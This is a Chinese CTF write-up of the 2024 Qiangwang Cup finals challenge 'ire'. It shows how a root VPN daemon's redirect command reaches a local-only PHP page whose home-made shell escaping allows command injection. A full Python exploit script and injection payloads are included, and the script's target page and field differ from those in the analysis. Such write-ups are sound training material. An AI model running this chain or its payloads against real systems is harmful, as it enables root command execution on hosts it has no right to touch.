---
赛事: 强网杯（第八届）
年份: 2024
阶段: 决赛（线下赛，2024-12-06 起，Jeopardy + RealWorld 双赛制）
题目: ire
方向: RealWorld
来源: https://dexterjie.github.io/2024/12/05/%E8%B5%9B%E9%A2%98%E5%A4%8D%E7%8E%B0/2024%E5%BC%BA%E7%BD%91%E6%9D%AF%E7%BA%BF%E4%B8%8B%E8%B5%9B
抓取时间: 2026-12-13
完整度: 摘要
---

# ire（RealWorld · 强网杯 2024 决赛（线下赛））

## 题面

线下赛 RealWorld（RW）赛制：现场给定真实环境，限时挖洞并达成指定效果。

附件给出一台 Ubuntu 64-bit 22.04.5 LTS 虚拟机（环境与展示区相同、仅密码不同），
/home/game 目录下有 start.sh，可执行它启动题目环境（提供的虚拟机中已通过服务启动）。
要求：挖掘并利用相关程序漏洞实现**任意命令执行**；若靶机弹出计算器则挑战成功。

- 虚拟机账号：game / game
- 台上拓扑：交换机同时连接选手攻击机与靶机，靶机用 VMware（最新版）启动该 Ubuntu 环境并以 game 用户登录
- 展示目标：选手携带攻击机接入靶机所在网段做脆弱性检测，规定时间内靶机弹出计算器即成功

## 题目信息（原文引用）

> 题目信息： 题目名称：ire 旗帜名称：IRE 题目描述：附件中给出了一台Ubunt64-bit 22.04.5 LTS虚拟机，环境和展示区相同但密码不同。虚拟机/home/game目录中有start.sh脚本，选手可以执行start.sh脚本启动题目环境（提供的虚拟机中已经通过服务启动）。请挖掘并利用相关程序的漏洞，实现任意命令执行，若靶机弹出计算器则挑战成功。 附件信息：虚拟机用户名和口令为game/game 台上拓扑：交换机同时连接选手攻击机和靶机。靶机中使用vmware（最新版）启动附件中的Ubunt64-bit 22.04.5 LTS环境，并以game用户登录。 展示目标：选手携带自己的攻击机上台，接入靶机所在网段开始进行脆弱性检测，若在规定时间内靶机弹出计算器，即为挑战成功。

压缩包密码：`8JjD9sfvHH05`。

本题是 RW 里少见的**有完整公开题解**的一题（另有专帖），下文按专帖内容整理。

## 分析

### 1. 摸环境

`start.sh`：

```
#!/bin/bash
LD_PRELOAD=/home/game/libstrongswan.so.0 /home/game/sbgwd
```

`ss -tuln` 见两个关键监听：`0.0.0.0:45443`（sbgwd）与 `127.0.0.1:80`（本机 web，仅本地）：

```
tcp LISTEN 0 4096 0.0.0.0:45443 0.0.0.0:*
tcp LISTEN 0 511 127.0.0.1:80 127.0.0.1:*
```

启动方式为 systemd 服务、以 root 运行：

```
[Service]
ExecStart=/home/game/start.sh
Restart=on-failure
User=root
Group=root
```

`systemctl status` 可见 `sbgwd` 打印 `2.0.0.113 (20231117) ready`。
手动 `strace` 起服务能看到它去读证书与私钥；日志里直接给出路径：

```
listen_port : 45443
private_key_path : /etc/ssl/private/ssgw_ssl.key
server_cert_path : /etc/ssl/certs/ssgw_cert.pem
```

### 2. 逆 sbgwd，确认是 VPN 程序

主函数 `sub_B9E0` 按 `__ROL2__(*(_WORD *)ptr->opt, 8)` 分派命令（0 LOGIN / 1 Logout / 2 POLICY /
3 SESSION / 5 SET_REDIRECT / 6 VPN_AUTH / 7 GET_VERSION）。协议结构由逆向得出：

```
b'SlSp' + p32(data_size) + p8(version) + p8(VPN_auth_flag) + b'b'*10 + p16(opt) + p16(opt7_flag) + p32(ip)
```

5 号命令 `SET_REDIRECT` 里 `memcpy(host, v4, v5 - v4)` 是栈溢出，但**无回显、无法泄漏地址**，作者据此放弃。

### 3. 用 5 号命令当跳板，打本地 80 端口

5 号命令本身是 VPN 的重定向功能 —— 借它可以把连接转到靶机上**只对本地开放**的 `127.0.0.1:80`。
本地 web 里有 `ldapTest.php`：

```
find / -name ldapTest.php
/var/www/html/ldapTest.php
```

漏洞点是出题人自实现的 `escapeshellarg_jp`：字符串外面会被加 `'`，输入里的 `'` 也会被转义成 `\'`，
但它仍然能起到**闭合前一个 `'`** 的作用，再用 `#` 注释掉后面的 shell 命令即可任意命令执行。
控制 `password` 为：

```
';ls;#
```

实际拼成 `xx '\'; ls;  #'`，`ls` 被执行。

## exp / 脚本

打通用的 py 脚本（先发一条 `SET_REDIRECT` 建隧道，再在同一 SSL 连接上发 HTTP 请求；
`gnome-calculator` 即弹计算器的动作）：

```
import socket
import ssl
from pwn import *
import time
import json

def create_ssl_context(certfile, keyfile):
    context = ssl.create_default_context(ssl.Purpose.SERVER_AUTH)
    context.check_hostname = False
    context.verify_mode = ssl.CERT_NONE
    context.load_cert_chain(certfile=certfile, keyfile=keyfile)
    return context

def create_ssl_connection(hostname, port, context):
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    ssl_sock = context.wrap_socket(sock, server_hostname=hostname)
    ssl_sock.connect((hostname, port))
    return ssl_sock

hostname = '192.168.128.137'
port = 45443
data = '''username=admin'";gnome-calculator;"test1";"&password=123'''
content_length = len(data)
request  = f"POST /login.php HTTP/1.1\r\n"
request += f"Host: {hostname}\r\n"
request += "Content-Type: application/x-www-form-urlencoded\r\n"
request += f"Content-Length: {content_length}\r\n"
request += "Connection: close\r\n"
request += "\r\n"
request += data

def main():
    certfile = './csr'
    keyfile  = './key'
    ssl_context = create_ssl_context(certfile, keyfile)
    ssl_sock = create_ssl_connection(hostname, port, ssl_context)
    try:
        # 构造 SET_REDIRECT(5) 包，把目标指到 127.0.0.1:80
        data = b''
        data += b'a' * 0x10
        data += b'127.0.0.1:80'
        pl  = b'SlSP' + p32(len(data), endian='big') + p8(1) + p8(0) + b'b' * 5 + p8(1) + b'b' * 4
        pl += p16(5, endian='big') + p16(0x1, endian='big')
        pl += data
        ssl_sock.sendall(pl)
        sleep(1)
        ssl_sock.sendall(request.encode())
        response  = ssl_sock.recv(4096)
        response += ssl_sock.recv(4096)
        print(b'response -> ' + response)
    finally:
        ssl_sock.close()

if __name__ == '__main__':
    main()
```

## flag / 成果判定

判定标准为靶机弹出计算器（任意命令执行），无 flag 字符串。
